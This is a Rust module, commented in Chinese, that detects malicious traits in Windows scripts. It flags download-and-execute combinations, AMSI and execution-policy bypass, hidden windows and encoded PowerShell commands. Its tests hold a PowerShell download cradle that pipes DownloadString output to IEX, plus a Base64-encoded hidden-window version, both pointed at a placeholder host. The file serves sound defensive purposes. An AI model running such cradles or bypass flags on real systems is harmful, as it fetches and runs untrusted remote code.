//! 纯 Rust 脚本特征分析（零额外依赖）。
//! 覆盖 PowerShell / BAT / CMD / VBS / JS / HTA / WSF 常见攻击特征，
//! 并尝试解码 `-EncodedCommand` 的 UTF-16LE Base64 载荷进行二次检查。
//!
//! 降噪原则：单一常见管理词（如仅出现 Invoke-WebRequest）只给 `notes`（提示）；
//! 命中高危组合（如 下载+执行、编码载荷+隐藏/绕过、或 >= 2 类可疑指标）才计入 `alerts`（命中）。

use std::path::Path;

#[derive(Debug, Default, Clone)]
pub struct ScriptSummary {
    pub is_script: bool,
    pub decoded_preview: Option<String>,
    /// 高置信度可疑告警（计入命中，但不标 exact，不自动隔离）
    pub alerts: Vec<String>,
    /// 低强度风险提示（单独出现不计入命中）
    pub notes: Vec<String>,
}

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "hta", "wsf", "wsh",
];

pub fn is_script_name(name: &str) -> bool {
    Path::new(name)
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|ext| SCRIPT_EXTS.iter().any(|x| ext.eq_ignore_ascii_case(x)))
}

fn b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let clean: Vec<u8> = input.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if clean.len() < 16 || !clean.len().is_multiple_of(4) {
        return None;
    }
    let mut out = Vec::with_capacity(clean.len() * 3 / 4);
    for chunk in clean.chunks(4) {
        let a = b64_val(chunk[0])?;
        let b = b64_val(chunk[1])?;
        out.push((a << 2) | (b >> 4));
        if chunk[2] != b'=' {
            let c = b64_val(chunk[2])?;
            out.push((b << 4) | (c >> 2));
            if chunk[3] != b'=' {
                let d = b64_val(chunk[3])?;
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn decode_utf16le_if_printable(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 8 || !bytes.len().is_multiple_of(2) {
        return None;
    }
    let units: Vec<u16> = bytes
        .as_chunks::<2>()
        .0
        .iter()
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let s = String::from_utf16(&units).ok()?;
    let printable = s
        .chars()
        .filter(|c| !c.is_control() || matches!(c, '\r' | '\n' | '\t'))
        .count();
    if printable * 10 >= s.chars().count() * 8 {
        Some(s)
    } else {
        None
    }
}

/// 从命令行文本里提取 PowerShell `-enc` / `-EncodedCommand` 后的 Base64 参数并尝试解码。
fn extract_encoded_command(text: &str) -> Option<String> {
    let tokens: Vec<&str> = text.split_whitespace().collect();
    for i in 0..tokens.len() {
        let flag = tokens[i].to_ascii_lowercase();
        if matches!(
            flag.as_str(),
            "-enc" | "-enco" | "-encod" | "-encode" | "-encoded" | "-encodedcommand" | "/enc"
        ) {
            if let Some(val) = tokens.get(i + 1) {
                let trimmed = val.trim_matches(|c| c == '"' || c == '\'');
                if let Some(raw) = decode_base64(trimmed) {
                    if let Some(decoded) = decode_utf16le_if_printable(&raw) {
                        return Some(decoded);
                    }
                    if let Ok(utf8) = String::from_utf8(raw) {
                        if utf8.is_ascii() {
                            return Some(utf8);
                        }
                    }
                }
            }
        }
    }
    None
}

fn contains_any<'p>(lower: &str, patterns: &[&'p str]) -> Vec<&'p str> {
    let mut hits = Vec::new();
    for &p in patterns {
        if lower.contains(p) {
            hits.push(p);
        }
    }
    hits
}

pub fn analyze_script(name: &str, data: &[u8]) -> ScriptSummary {
    let mut out = ScriptSummary::default();
    if !is_script_name(name) || data.is_empty() || data.len() > 2 * 1024 * 1024 {
        return out;
    }
    // 跳过明显二进制文件（不含 UTF-16 BOM 且含大量 NUL）
    let text = if data.starts_with(&[0xFF, 0xFE]) && data.len().is_multiple_of(2) {
        let units: Vec<u16> = data[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        String::from_utf16_lossy(&units)
    } else if data.iter().take(512).filter(|&&b| b == 0).count() > 8 {
        return out;
    } else {
        String::from_utf8_lossy(data).into_owned()
    };

    out.is_script = true;

    let decoded = extract_encoded_command(&text);
    let combined = match &decoded {
        Some(d) => {
            let preview: String = d.chars().take(120).collect();
            out.decoded_preview = Some(preview);
            format!("{text}\n{d}")
        }
        None => text.clone(),
    };
    let lower = combined.to_ascii_lowercase();

    let download = contains_any(
        &lower,
        &[
            "downloadstring",
            "downloadfile",
            "invoke-webrequest",
            "net.webclient",
            "start-bitstransfer",
            "certutil -urlcache",
            "xmlhttp",
        ],
    );
    let exec = contains_any(
        &lower,
        &[
            "invoke-expression",
            "executeglobal(",
            "eval(",
            "frombase64string",
            "scriptblock::create",
        ],
    );
    let has_iex_word = lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
        .any(|w| w == "iex");
    let stealth = contains_any(
        &lower,
        &[
            "-windowstyle hidden",
            "-w hidden",
            "-executionpolicy bypass",
            "-ep bypass",
            "amsiutils",
            "amsiinitfailed",
        ],
    );
    let lolbin = contains_any(
        &lower,
        &[
            "wscript.shell",
            "mshta ",
            "rundll32 ",
            "regsvr32 /s",
            "schtasks /create",
            "sc create ",
        ],
    );

    let has_download = !download.is_empty();
    let has_exec = !exec.is_empty() || has_iex_word;
    let has_stealth = !stealth.is_empty();
    let has_lolbin = !lolbin.is_empty();

    if let Some(preview) = &out.decoded_preview {
        let msg = format!(
            "脚本含 PowerShell 编码命令 (-EncodedCommand)，解码片段: {}",
            preview.replace(['\r', '\n'], " ")
        );
        if has_download || has_exec || has_stealth {
            out.alerts.push(msg);
        } else {
            out.notes.push(msg);
        }
    }

    if has_download && has_exec {
        let mut e = exec.to_vec();
        if has_iex_word {
            e.push("iex");
        }
        out.alerts.push(format!(
            "脚本特征: 同时包含远程下载 ({}) 与动态执行 ({})",
            download.join(", "),
            e.join(", ")
        ));
    } else if has_download {
        out.notes.push(format!(
            "脚本特征: 含下载调用 ({})，常见于安装/更新脚本",
            download.join(", ")
        ));
    } else if has_exec {
        let mut e = exec.to_vec();
        if has_iex_word {
            e.push("iex");
        }
        out.notes
            .push(format!("脚本特征: 含动态执行/解码 ({})", e.join(", ")));
    }

    if has_stealth && (has_download || has_exec || has_lolbin) {
        out.alerts.push(format!(
            "脚本特征: 含隐藏/绕过参数 ({}) 并伴随执行或下载",
            stealth.join(", ")
        ));
    } else if has_stealth {
        out.notes.push(format!(
            "脚本特征: 含策略绕过或隐藏参数 ({})",
            stealth.join(", ")
        ));
    }

    if has_lolbin && (has_download || has_exec || has_stealth) {
        out.alerts.push(format!(
            "脚本特征: 调用系统工具/持久化 ({}) 并伴随下载或执行",
            lolbin.join(", ")
        ));
    } else if has_lolbin {
        out.notes
            .push(format!("脚本特征: 调用系统工具 ({})", lolbin.join(", ")));
    }

    // 高度混淆特征：大量 PowerShell 转义符 ` 或 BAT ^
    let backticks = text.bytes().filter(|&b| b == b'`').count();
    let carets = text.bytes().filter(|&b| b == b'^').count();
    if (backticks >= 25 && backticks * 20 > text.len())
        || (carets >= 25 && carets * 15 > text.len())
    {
        out.alerts.push(format!(
            "脚本特征: 疑似字符串混淆（转义符密度异常：backtick={backticks}, caret={carets}）"
        ));
    }

    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn benign_script_and_single_download_do_not_alert() {
        let clean = analyze_script("hello.ps1", b"Write-Host 'hello world'");
        assert!(clean.is_script && clean.alerts.is_empty());

        let single = analyze_script(
            "update.ps1",
            b"Invoke-WebRequest -Uri https://example.com/app.zip -OutFile app.zip",
        );
        assert!(single.alerts.is_empty());
        assert!(!single.notes.is_empty());
    }

    #[test]
    fn download_and_execute_alerts_with_evidence() {
        let bad = analyze_script(
            "drop.ps1",
            b"(New-Object Net.WebClient).DownloadString('http://x') | IEX",
        );
        assert!(!bad.alerts.is_empty());
        assert!(bad.alerts[0].contains("downloadstring"));
        assert!(bad.alerts[0].contains("iex"));
    }

    #[test]
    fn encoded_command_is_decoded_and_inspected() {
        // UTF-16LE base64 for: "IEX (New-Object Net.WebClient).DownloadString('http://x')"
        let b64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AeAAnACkA";
        let cmd = format!("powershell -NoP -w hidden -EncodedCommand {b64}");
        let res = analyze_script("launch.cmd", cmd.as_bytes());
        assert!(res.decoded_preview.is_some());
        assert!(res.alerts.len() >= 2);
    }
}
